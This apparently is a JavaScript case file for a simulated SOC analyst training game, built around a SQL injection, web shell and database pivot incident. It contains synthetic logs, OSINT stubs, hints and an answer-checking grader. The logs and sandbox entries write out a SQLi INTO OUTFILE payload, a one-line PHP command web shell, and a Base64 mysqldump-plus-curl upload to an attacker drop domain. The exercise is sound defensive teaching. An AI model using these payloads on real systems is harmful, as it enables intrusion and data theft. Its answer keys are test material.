/* ==========================================================================
   SENTINEL OS // Case 13 Dataset (INC-2026-13)
   "SQL Injection, Web Shell & Internal Network Pivot" (Hard)
   80 Logs across 4 Hosts (DMZ-PORTAL-01, DB-PROD-02, APP-INT-04, FW-EDGE-01),
   Heavy Web Access Noise + 2 Verifiable Red Herrings, SQLi INTO OUTFILE ->
   /var/www/html/uploads/img_cache.php Web Shell -> Base64 Command in Decoder ->
   Pivot to DB-PROD-02 -> Sandbox + curl -I + Threat Forum Attribution
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS || typeof CTIOS.registerCase !== 'function') return;

  const WEBSHELL_SHA256 =
    '8c4f2e19a7b305d6e1f4a9c2b8d70315f6a4e2c9d8b1037a5e2f4c8d9a1b6e34';
  const ATTACKER_IP = '91.240.118.162';
  const DROP_DOMAIN = 'static-drop-eu.org';

  // Exact Base64 command passed to web shell ?cmd=
  // Decodes via Decoder `From Base64` (or Terminal `base64 -d`) to:
  // mysqldump -h 10.42.30.12 -u portal_ro customers_eu > /var/www/html/uploads/.cache.gz && curl -sT /var/www/html/uploads/.cache.gz https://static-drop-eu.org/in
  const WEBSHELL_CMD_B64 =
    'bXlzcWxkdW1wIC1oIDEwLjQyLjMwLjEyIC11IHBvcnRhbF9ybyBjdXN0b21lcnNfZXUgPiAvdmFyL3d3dy9odG1sL3VwbG9hZHMvLmNhY2hlLmd6ICYmIGN1cmwgLXNUIC92YXIvd3d3L2h0bWwvdXBsb2Fkcy8uY2FjaGUuZ3ogaHR0cHM6Ly9zdGF0aWMtZHJvcC1ldS5vcmcvaW4=';

  function buildCase13Logs() {
    const noiseTemplates = [
      { host: 'DMZ-PORTAL-01', eventType: 'Network', source: 'nginx-access', details: 'HTTP 200 GET /api/v1/shipments/track?id=MRD-98214 from 195.84.160.22 (Mozilla/5.0, 12 ms)', payload: { src_ip: '195.84.160.22', url: '/api/v1/shipments/track?id=MRD-98214', http_status: 200 } },
      { host: 'DMZ-PORTAL-01', eventType: 'Network', source: 'nginx-access', details: 'HTTP 200 GET /healthz from 10.42.10.22 (UptimeBot-HealthCheck/2.1 — authorized monitoring bot)', payload: { src_ip: '10.42.10.22', url: '/healthz', user_agent: 'UptimeBot-HealthCheck/2.1', http_status: 200 } },
      { host: 'DMZ-PORTAL-01', eventType: 'Network', source: 'waf-modsec', details: 'BLOCKED 403 GET /wp-login.php?q=%27OR%201=1-- from 10.42.10.55 (Authorized Qualys-WebScan-EU compliance scanner)', payload: { src_ip: '10.42.10.55', url: '/wp-login.php', http_status: 403, note: 'Authorized Qualys compliance scan' } },
      { host: 'APP-INT-04', eventType: 'Process', source: 'java', details: 'Internal shipment microservice health ping passed (heap 44%)', payload: { process_name: 'java', host_ip: '10.42.30.14' } },
      { host: 'DB-PROD-02', eventType: 'Auth', source: 'mysqld', details: 'Routine SELECT query by app_service from 10.42.30.14 (APP-INT-04, 18 rows)', payload: { user: 'app_service', src_ip: '10.42.30.14', host_ip: '10.42.30.12' } },
      { host: 'FW-EDGE-01', eventType: 'Network', source: 'pan-fw', details: 'ALLOW HTTPS 195.84.160.22:51812 -> 10.42.50.10:443 (DMZ-PORTAL-01 customer portal traffic, 9.4 KB)', payload: { src_ip: '195.84.160.22', dest_ip: '10.42.50.10', action: 'ALLOW' } },
      { host: 'DMZ-PORTAL-01', eventType: 'Network', source: 'nginx-access', details: 'HTTP 200 GET /static/app.bundle.js from 89.176.42.19 (384 KB)', payload: { src_ip: '89.176.42.19', url: '/static/app.bundle.js', http_status: 200 } },
      { host: 'DMZ-PORTAL-01', eventType: 'Network', source: 'nginx-access', details: 'HTTP 404 GET /.env from 185.220.101.9 (opportunistic internet scanner blocked)', payload: { src_ip: '185.220.101.9', url: '/.env', http_status: 404 } }
    ];

    const pinned = {
      16: {
        timestamp: '2026-12-01 06:09:12.404',
        host: 'DMZ-PORTAL-01',
        eventType: 'Network',
        source: 'nginx-access',
        details: 'ALERT SQL Injection Payload (200 OK — WAF bypassed): POST /api/v1/invoice/search?q=1\' UNION SELECT "<?php system(base64_decode($_REQUEST[\'cmd\'])); ?>" INTO OUTFILE "/var/www/html/uploads/img_cache.php"-- - from ' + ATTACKER_IP,
        payload: { src_ip: ATTACKER_IP, url: '/api/v1/invoice/search', http_status: 200, attack: 'SQLi INTO OUTFILE', dropped_file: '/var/www/html/uploads/img_cache.php' }
      },
      21: {
        timestamp: '2026-12-01 06:09:14.119',
        host: 'DMZ-PORTAL-01',
        eventType: 'Process',
        source: 'mysqld',
        details: 'File Created in Webroot: /var/www/html/uploads/img_cache.php written by mysqld (SHA-256: ' + WEBSHELL_SHA256 + ')',
        payload: { process_name: 'mysqld', file_path: '/var/www/html/uploads/img_cache.php', sha256: WEBSHELL_SHA256 }
      },
      29: {
        timestamp: '2026-12-01 06:11:02.881',
        host: 'DMZ-PORTAL-01',
        eventType: 'Network',
        source: 'nginx-access',
        details: 'ALERT Web Shell Recon: HTTP 200 GET /uploads/img_cache.php?cmd=aWQgJiYgaXAgYWRkcg== from ' + ATTACKER_IP + ' (User-Agent: curl/8.5.0)',
        payload: { src_ip: ATTACKER_IP, url: '/uploads/img_cache.php?cmd=aWQgJiYgaXAgYWRkcg==', http_status: 200 }
      },
      34: {
        timestamp: '2026-12-01 06:11:03.205',
        host: 'DMZ-PORTAL-01',
        eventType: 'Process',
        source: 'php-fpm',
        details: 'ALERT Web Shell Execution: www-data spawned /bin/sh -c "id && ip addr" from /var/www/html/uploads/img_cache.php',
        payload: { user: 'www-data', process_name: 'php-fpm', parent_script: '/var/www/html/uploads/img_cache.php', command_line: 'id && ip addr' }
      },
      45: {
        timestamp: '2026-12-01 06:14:28.610',
        host: 'DMZ-PORTAL-01',
        eventType: 'Network',
        source: 'nginx-access',
        details: 'ALERT Web Shell Pivot Command: HTTP 200 POST /uploads/img_cache.php?cmd=' + WEBSHELL_CMD_B64 + ' from ' + ATTACKER_IP,
        payload: { src_ip: ATTACKER_IP, url: '/uploads/img_cache.php?cmd=' + WEBSHELL_CMD_B64, http_status: 200, encoded_cmd: WEBSHELL_CMD_B64 }
      },
      49: {
        timestamp: '2026-12-01 06:14:30.112',
        host: 'DB-PROD-02',
        eventType: 'Auth',
        source: 'mysqld',
        details: 'ALERT Internal Pivot Dump: Remote MySQL login for portal_ro from 10.42.50.10 (DMZ-PORTAL-01 -> DB-PROD-02 10.42.30.12) executed full mysqldump of customers_eu (94,200 rows)',
        payload: { user: 'portal_ro', src_ip: '10.42.50.10', host_ip: '10.42.30.12', database: 'customers_eu', rows_dumped: 94200 }
      },
      57: {
        timestamp: '2026-12-01 06:15:08.304',
        host: 'DMZ-PORTAL-01',
        eventType: 'DNS',
        source: 'curl',
        details: 'Query A ' + DROP_DOMAIN + ' -> ' + ATTACKER_IP,
        payload: { src_ip: '10.42.50.10', query: DROP_DOMAIN, answer: ATTACKER_IP }
      },
      61: {
        timestamp: '2026-12-01 06:15:11.904',
        host: 'FW-EDGE-01',
        eventType: 'Network',
        source: 'pan-fw',
        details: 'ALERT Exfiltration Over HTTPS PUT: TCP 10.42.50.10:49104 -> ' + ATTACKER_IP + ':443 (Host: ' + DROP_DOMAIN + ', PUT /in/.cache.gz, 82.6 MB customer DB dump)',
        payload: { src_ip: '10.42.50.10', dest_ip: ATTACKER_IP, dest_domain: DROP_DOMAIN, url: 'https://' + DROP_DOMAIN + '/in', bytes_out: 86612377 }
      },
      76: {
        timestamp: '2026-12-01 06:19:02.008',
        host: 'DMZ-PORTAL-01',
        eventType: 'Process',
        source: 'EDR-Linux',
        details: 'P1 Escalation: php-fpm spawned mysqldump & curl from web shell /var/www/html/uploads/img_cache.php targeting DB-PROD-02 (10.42.30.12)',
        payload: { alert_id: 'INC-2026-13', webshell: '/var/www/html/uploads/img_cache.php', target_host: 'DB-PROD-02' }
      }
    };

    const out = [];
    for (let i = 0; i < 80; i += 1) {
      const id = 'EVT-' + (13001 + i);
      if (pinned[i]) {
        out.push(Object.assign({ id: id }, pinned[i]));
        continue;
      }
      const tpl = noiseTemplates[i % noiseTemplates.length];
      const totalSec = i * 18 + 2;
      const mins = Math.floor(totalSec / 60);
      const secs = totalSec % 60;
      const ts = '2026-12-01 06:' + String(mins).padStart(2, '0') + ':' + String(secs).padStart(2, '0') + '.' + String((i * 167) % 997).padStart(3, '0');
      out.push({
        id: id,
        timestamp: ts,
        host: tpl.host,
        eventType: tpl.eventType,
        source: tpl.source,
        details: tpl.details,
        payload: Object.assign({ event_id: id }, tpl.payload)
      });
    }
    return out;
  }

  const case13 = {
    caseId: 'INC-2026-13',
    title: 'SQL Injection, Web Shell & Internal Network Pivot',
    shortLabel: 'INC-2026-13 — SQLi, Web Shell & Pivot (Hard)',
    difficulty: 'Hard',
    affectedAsset: 'DMZ-PORTAL-01 / DB-PROD-02 / APP-INT-04 / FW-EDGE-01',

    emails: [
      {
        id: 'c13-mail-001',
        fromName: 'Web App Security SOC',
        fromEmail: 'appsec-soc@meridian-logistics.eu',
        to: 'cti-desk@meridian-logistics.eu',
        date: '2026-12-01 06:21',
        dateHeader: 'Tue, 01 Dec 2026 06:21:00 +0000',
        subject: '[P1 ESCALATION] PHP Process Spawning mysqldump & Outbound Upload on DMZ-PORTAL-01',
        snippet: 'Linux EDR alerted on php-fpm spawning mysqldump against an internal database host and uploading 82.6 MB...',
        escalated: true,
        attachments: [],
        body:
          'CTI Desk,\n\n' +
          'Our DMZ customer portal `DMZ-PORTAL-01` (`10.42.50.10`) triggered a P1 alert after `php-fpm` spawned shell commands, dumped an internal database, and uploaded 82.6 MB over HTTPS.\n\n' +
          'Ignore the scheduled Qualys scanner (`10.42.10.55`) and UptimeBot health checks (`10.42.10.22`). Determine:\n' +
          '  1. The exploited web host/endpoint and how the attacker wrote a PHP web shell (`UNION SELECT ... INTO OUTFILE`).\n' +
          '  2. The web shell filename / SHA-256 (inspect in Malware Sandbox & VirusTotal).\n' +
          '  3. Decode the Base64 `?cmd=` query parameter in **Decoder** to prove which internal host was pivoted to and where data went.\n' +
          '  4. Attribute the attacker IP via `curl -I`, Shodan, GeoIP Map, and Threat Forum.\n\n' +
          '— Web App Security SOC',
        rawSource:
          'From: Web App Security SOC <appsec-soc@meridian-logistics.eu>\n' +
          'To: cti-desk@meridian-logistics.eu\n' +
          'Date: Tue, 01 Dec 2026 06:21:00 +0000\n' +
          'Subject: [P1 ESCALATION] PHP Process Spawning mysqldump & Outbound Upload on DMZ-PORTAL-01\n' +
          'X-Meridian-Ticket: INC-2026-13'
      },
      {
        id: 'c13-mail-002',
        fromName: 'Compliance Scanning Ops',
        fromEmail: 'compliance-scan@meridian-logistics.eu',
        to: 'soc-team@meridian-logistics.eu',
        date: '2026-12-01 05:30',
        dateHeader: 'Tue, 01 Dec 2026 05:30:00 +0000',
        subject: 'Authorized WAF Noise: Qualys-WebScan-EU (10.42.10.55) & UptimeBot',
        snippet: '403 blocks from 10.42.10.55 on /wp-login.php and 200 GET /healthz from 10.42.10.22 are authorized baselines...',
        escalated: false,
        attachments: [],
        body:
          'SOC,\n\n' +
          'Authorized baselines running on DMZ-PORTAL-01 this morning:\n' +
          '  - `10.42.10.55`: Qualys-WebScan-EU automated WAF compliance tests (blocked with HTTP 403)\n' +
          '  - `10.42.10.22`: UptimeBot-HealthCheck/2.1 polling `/healthz`\n\n' +
          '— Compliance Scanning Ops',
        rawSource:
          'From: Compliance Scanning Ops <compliance-scan@meridian-logistics.eu>\n' +
          'To: soc-team@meridian-logistics.eu\n' +
          'Date: Tue, 01 Dec 2026 05:30:00 +0000\n' +
          'Subject: Authorized WAF Noise: Qualys-WebScan-EU (10.42.10.55) & UptimeBot'
      }
    ],

    logs: buildCase13Logs(),

    osint: {
      hq: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },

      virustotal: {
        [WEBSHELL_SHA256]: {
          indicator: WEBSHELL_SHA256,
          type: 'File (PHP Web Shell)',
          label: 'WebShell.PHP.B64Exec.ImgCache',
          verdict: 'malicious',
          detections: 52,
          totalEngines: 72,
          tags: ['webshell', 'php', 'sqli-drop', 'rce'],
          metadata: {
            'File Name': 'img_cache.php',
            'Path': '/var/www/html/uploads/img_cache.php',
            'Method': 'system(base64_decode($_REQUEST["cmd"]))'
          },
          vendors: [
            { engine: 'ESET-NOD32', result: 'PHP/WebShell.B64Cmd.Gen' },
            { engine: 'CrowdStrike', result: 'Malicious.PHP.WebShell' }
          ]
        },
        [ATTACKER_IP]: {
          indicator: ATTACKER_IP,
          type: 'IPv4 Address',
          label: 'Initial Access Broker SQLi & Exfil Host (Belgrade, RS)',
          verdict: 'malicious',
          detections: 35,
          totalEngines: 92,
          tags: ['sqli-actor', 'webshell-c2', 'iab-broker'],
          metadata: {
            'ASN / Org': 'AS210558 BalkanNet VPS (Belgrade, RS)',
            'Hosted Domain': DROP_DOMAIN,
            'Tracked Actor': 'sql_broker_rs (Initial Access Broker)'
          },
          vendors: [
            { engine: 'Mandiant Threat Intel', result: 'IAB.SQLBroker.ExploitHost' },
            { engine: 'Proofpoint ET', result: 'ET EXPLOIT SQLi INTO OUTFILE WebShell' }
          ]
        },
        [DROP_DOMAIN]: {
          indicator: DROP_DOMAIN,
          type: 'Domain',
          label: 'Attacker HTTPS Exfiltration Drop Server',
          verdict: 'malicious',
          detections: 26,
          totalEngines: 92,
          tags: ['exfil-drop', 'iab'],
          metadata: { 'Resolved IP': ATTACKER_IP, 'Registered': '2026-11-20 UTC' },
          vendors: [{ engine: 'URLhaus', result: 'Malicious Exfil Drop' }]
        }
      },

      whois: {
        [ATTACKER_IP]: {
          query: ATTACKER_IP,
          objectType: 'IPv4 Netblock',
          registrar: 'RIPE NCC',
          created: '2022-07-19 UTC',
          updated: '2026-11-20 UTC',
          expires: 'N/A (Allocated Netblock)',
          registrantOrg: 'BalkanNet Dedicated Hosting DOO',
          registrantCountry: 'RS',
          asn: 'AS210558',
          cidr: '91.240.118.0/24',
          status: ['ASSIGNED PA'],
          nameServers: ['ns1.balkannet.rs'],
          abuseEmail: 'abuse@balkannet.rs'
        },
        [DROP_DOMAIN]: {
          query: DROP_DOMAIN,
          objectType: 'Domain',
          registrar: 'NameSilo, LLC',
          created: '2026-11-20 09:42:00 UTC',
          updated: '2026-11-20 09:45:00 UTC',
          expires: '2027-11-20 09:42:00 UTC',
          registrantOrg: 'REDACTED FOR PRIVACY',
          registrantCountry: 'US',
          status: ['clientTransferProhibited'],
          nameServers: ['ns1.dnsowl.com', 'ns2.dnsowl.com'],
          abuseEmail: 'abuse@namesilo.com'
        }
      },

      shodanAliases: {
        [DROP_DOMAIN]: ATTACKER_IP
      },

      shodan: {
        [ATTACKER_IP]: {
          ip: ATTACKER_IP,
          hostnames: [DROP_DOMAIN],
          org: 'BalkanNet Dedicated Hosting DOO',
          isp: 'BalkanNet Transit RS',
          asn: 'AS210558',
          country: 'Serbia (Belgrade)',
          lastSeen: '2026-12-01 05:55 UTC',
          services: [
            {
              port: 443,
              proto: 'TCP/HTTPS',
              product: 'nginx/1.24.0',
              banner: 'HTTP/1.1 200 OK\nServer: nginx/1.24.0\nX-Drop-Tag: sql_broker_rs\nTLS-CN: ' + DROP_DOMAIN
            }
          ]
        }
      },

      geoip: {
        [ATTACKER_IP]: {
          ip: ATTACKER_IP,
          city: 'Belgrade',
          country: 'Serbia',
          lat: 44.7866,
          lon: 20.4489,
          asn: 'AS210558',
          org: 'BalkanNet Dedicated Hosting DOO',
          verdict: 'malicious',
          context: 'Source of SQLi exploit against DMZ-PORTAL-01 & HTTPS PUT receiver (static-drop-eu.org) for 82.6 MB DB-PROD-02 dump.'
        },
        '195.84.160.22': {
          ip: '195.84.160.22',
          city: 'Stockholm',
          country: 'Sweden',
          lat: 59.3293,
          lon: 18.0686,
          asn: 'AS1257',
          org: 'NordPort Partner Logistics',
          verdict: 'clean',
          context: 'Benign customer portal API traffic.'
        }
      },

      codePaste: [],

      threatForum: [
        {
          handle: 'sql_broker_rs',
          aliases: ['DBPivot', 'IAB-Balkan'],
          forum: 'Exploit.in / Initial Access Exchange',
          role: 'Initial Access Broker (SQLi -> Web Shell -> DB Exfil)',
          registered: '2023-02-14',
          reputation: 'Verified IAB Seller',
          summary:
            'Specializes in bypassing WAF filters on European logistics web portals using MySQL INTO OUTFILE PHP web shells (`img_cache.php`) and pivoting to backend MariaDB/MySQL servers.',
          keywords: ['sql_broker_rs', ATTACKER_IP, DROP_DOMAIN, 'img_cache.php'],
          linkedInfra: [
            { value: ATTACKER_IP, type: 'ipv4', label: 'Exploit & Drop Host' },
            { value: DROP_DOMAIN, type: 'domain', label: 'HTTPS PUT Receiver' }
          ],
          posts: [
            {
              title: '[ACCESS + DB] EU Freight Portal — DMZ Shell + 94k Customer Records',
              board: 'Corporate Access & SQLi',
              date: '2026-12-01',
              body:
                'Fresh SQLi INTO OUTFILE shell (`img_cache.php`) on EU logistics portal with direct pivot into internal MySQL prod host. Drop staged at static-drop-eu.org (X-Drop-Tag: sql_broker_rs).'
            }
          ]
        }
      ],

      sandbox: {
        [WEBSHELL_SHA256]: {
          filename: 'img_cache.php',
          sha256: WEBSHELL_SHA256,
          fileType: 'PHP Script (Web Shell)',
          size: '0.4 KB',
          verdict: 'malicious',
          score: 96,
          threatLabel: 'PHP Base64 Command Execution Web Shell',
          environment: 'Ubuntu 22.04 + PHP-FPM 8.2 Sandbox',
          processTree: [
            { depth: 0, name: 'php-fpm', pid: '4102', cmdline: 'php-fpm: /var/www/html/uploads/img_cache.php' },
            { depth: 1, name: '/bin/sh', pid: '4188', cmdline: 'mysqldump -h 10.42.30.12 -u portal_ro customers_eu > /var/www/html/uploads/.cache.gz' },
            { depth: 1, name: 'curl', pid: '4215', cmdline: 'curl -sT /var/www/html/uploads/.cache.gz https://' + DROP_DOMAIN + '/in' }
          ],
          networkActivity: [
            { type: 'Internal MySQL Pivot', dest: 'DB-PROD-02 (10.42.30.12:3306)', details: 'Remote mysqldump of customers_eu (94,200 rows)' },
            { type: 'HTTPS PUT Exfil', dest: 'https://' + DROP_DOMAIN + '/in (' + ATTACKER_IP + ':443)', details: 'Uploaded 82.6 MB compressed database dump' }
          ],
          persistence: [
            { kind: 'Web Shell', path: '/var/www/html/uploads/img_cache.php', value: '<?php system(base64_decode($_REQUEST["cmd"])); ?>' }
          ],
          strings: [
            '<?php system(base64_decode($_REQUEST[\'cmd\'])); ?>',
            'X-Drop-Tag: sql_broker_rs'
          ]
        }
      },

      strings: {
        'img_cache.php': {
          name: 'img_cache.php (/var/www/html/uploads/img_cache.php)',
          lines: [
            '<?php system(base64_decode($_REQUEST[\'cmd\'])); ?>',
            '# X-Drop-Tag: sql_broker_rs'
          ]
        }
      },

      httpHeaders: {
        ['https://' + DROP_DOMAIN + '/in']: [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.24.0',
          'X-Drop-Tag: sql_broker_rs',
          'Content-Length: 0'
        ],
        [DROP_DOMAIN]: [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.24.0',
          'X-Drop-Tag: sql_broker_rs'
        ]
      },

      dns: {
        [DROP_DOMAIN]: {
          A: [DROP_DOMAIN + '. 300 IN A ' + ATTACKER_IP]
        }
      }
    },

    teamchat: {
      triageChannelName: 'inc-2026-13-triage',
      triageTopic: 'P1 SQLi Web Shell & Internal DB Pivot · DMZ-PORTAL-01 -> DB-PROD-02',
      triageMessages: [
        {
          author: 'Web App Security SOC',
          initials: 'WA',
          role: 'SOC Alert',
          kind: 'bot',
          time: '06:21',
          body:
            'Hard Incident Opened (INC-2026-13): DMZ-PORTAL-01 was exploited via SQLi to write a PHP web shell and pivot into an internal database server. Reconstruct the attack chain and attribute the actor.'
        }
      ],
      dmMessages: [
        {
          author: 'Marek Novák',
          initials: 'MN',
          role: 'Lead CTI Analyst',
          kind: 'mentor',
          time: '06:22',
          body:
            'Filter out the Qualys 403 noise and UptimeBot health checks first. Use LogViewer Regex or `grep -E "UNION|OUTFILE|img_cache"` to locate the SQLi drop and Base64 `?cmd=` string, decode it in Decoder, and check `curl -I` / Shodan / Threat Forum for attribution.'
        }
      ],
      hints: [
        {
          id: 'h13-1',
          question: 'How do I find the SQLi exploit amidst all the nginx logs?',
          reply:
            'Run `grep -E "UNION|OUTFILE|img_cache" logs` in Terminal (or use LogViewer Regex) to jump past the 403 Qualys scan noise and find EVT-13017.'
        },
        {
          id: 'h13-2',
          question: 'How do I see what the attacker ran through the web shell?',
          reply:
            'Copy the Base64 value from `?cmd=` in EVT-13046 and decode it using **Decoder (`From Base64`)** to see the exact `mysqldump` target IP (`10.42.30.12` -> `DB-PROD-02`) and exfiltration URL.'
        },
        {
          id: 'h13-3',
          question: 'How do I attribute the attacker behind 91.240.118.162?',
          reply:
            'Run `curl -I https://static-drop-eu.org/in` in Terminal or inspect `91.240.118.162` in Shodan — look for the `X-Drop-Tag` header and search it in **Threat Forum**.'
        }
      ]
    },

    evaluation: {
      recommendedTlp: 'TLP:AMBER',
      tlpOptions: [
        { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
        { value: 'TLP:GREEN', label: 'TLP:GREEN — Community-wide sharing' },
        { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited organizational need-to-know' },
        { value: 'TLP:RED', label: 'TLP:RED — Named recipients only' }
      ],
      fields: [
        {
          key: 'exploitedHost',
          label: 'Exploited Web Host / Endpoint',
          hint: 'DMZ web host or vulnerable API path (/api/v1/invoice/search)',
          placeholder: 'e.g. DMZ-PORTAL-01 or /api/v1/invoice/search',
          stixType: 'host'
        },
        {
          key: 'webShell',
          label: 'Dropped Web Shell Filename or SHA-256',
          hint: 'PHP web shell written via INTO OUTFILE',
          placeholder: 'e.g. img_cache.php or SHA-256 hash',
          stixType: 'artifact'
        },
        {
          key: 'attackerIp',
          label: 'Attacker Source IP',
          hint: 'External IP executing SQLi & receiving the DB dump',
          placeholder: 'e.g. 91.240.x.x',
          stixType: 'ipv4'
        },
        {
          key: 'pivotedHost',
          label: 'Pivoted Internal Target Host',
          hint: 'Internal database server dumped via mysqldump',
          placeholder: 'e.g. DB-PROD-XX or 10.42.30.12',
          stixType: 'host'
        }
      ],
      mitreOptions: [
        { id: 'T1190', name: 'Exploit Public-Facing Application', tactic: 'Initial Access', correct: true, reason: 'SQL injection on /api/v1/invoice/search on DMZ-PORTAL-01 bypassed WAF.' },
        { id: 'T1505.003', name: 'Server Software Component: Web Shell', tactic: 'Persistence', correct: true, reason: 'UNION SELECT ... INTO OUTFILE dropped PHP web shell /var/www/html/uploads/img_cache.php.' },
        { id: 'T1021', name: 'Remote Services', tactic: 'Lateral Movement', correct: true, reason: 'Attacker pivoted from DMZ-PORTAL-01 over remote MySQL into internal host DB-PROD-02.' },
        { id: 'T1041', name: 'Exfiltration Over C2 Channel', tactic: 'Exfiltration', correct: true, reason: '82.6 MB customers_eu database dump uploaded via curl HTTPS PUT to static-drop-eu.org.' },
        { id: 'T1558.003', name: 'Kerberoasting', tactic: 'Credential Access', correct: false, reason: 'Distractor: No Kerberos or Active Directory abuse occurred.' },
        { id: 'T1195.002', name: 'Compromise Software Supply Chain', tactic: 'Initial Access', correct: false, reason: 'Distractor: Initial access was direct SQLi on a public portal, not supply chain.' }
      ],
      evaluate: function (draft, normalize, normalizePayload) {
        const items = [];

        const eh = normalizePayload(draft.exploitedHost || '');
        if (eh.indexOf('dmz-portal-01') !== -1 || eh.indexOf('/api/v1/invoice/search') !== -1 || eh === '10.42.50.10') {
          items.push({ label: 'Exploited Web Host / Endpoint', status: 'pass', detail: 'Accurate. DMZ-PORTAL-01 (/api/v1/invoice/search) was exploited via SQL injection.' });
        } else {
          items.push({ label: 'Exploited Web Host / Endpoint', status: 'miss', detail: 'Identify the exploited DMZ web server (DMZ-PORTAL-01) or vulnerable endpoint (/api/v1/invoice/search).' });
        }

        const ws = normalizePayload(draft.webShell || '').replace(/^sha-?256:\s*/i, '');
        if (ws.indexOf('img_cache.php') !== -1 || ws === WEBSHELL_SHA256) {
          items.push({ label: 'Dropped Web Shell', status: 'pass', detail: 'Accurate. /var/www/html/uploads/img_cache.php confirmed in EDR, VirusTotal, and Malware Sandbox.' });
        } else {
          items.push({ label: 'Dropped Web Shell', status: 'miss', detail: 'Identify the PHP web shell filename (img_cache.php) or SHA-256 written via INTO OUTFILE.' });
        }

        const ip = normalize(draft.attackerIp || '');
        if (ip === ATTACKER_IP) {
          items.push({ label: 'Attacker Source IP', status: 'pass', detail: 'Accurate. 91.240.118.162 (Belgrade, RS — sql_broker_rs) exploited the portal and received the dump.' });
        } else if (ip === '10.42.10.55' || ip === '10.42.10.22') {
          items.push({ label: 'Attacker Source IP', status: 'miss', detail: 'Red Herring: ' + ip + ' is an authorized internal scanner/monitoring bot.' });
        } else {
          items.push({ label: 'Attacker Source IP', status: 'miss', detail: 'Identify the external attacker IP from EVT-13017 / EVT-13046 / FW-EDGE-01.' });
        }

        const ph = String(draft.pivotedHost || '').trim().toUpperCase();
        if (ph === 'DB-PROD-02' || ph === '10.42.30.12') {
          items.push({ label: 'Pivoted Internal Target Host', status: 'pass', detail: 'Accurate. Attacker pivoted from DMZ-PORTAL-01 to DB-PROD-02 (10.42.30.12) to dump customers_eu.' });
        } else {
          items.push({ label: 'Pivoted Internal Target Host', status: 'miss', detail: 'Decode the Base64 ?cmd= command in Decoder and check internal MySQL logs for the pivoted host.' });
        }

        return items;
      }
    }
  };

  CTIOS.registerCase(case13);
})(window);
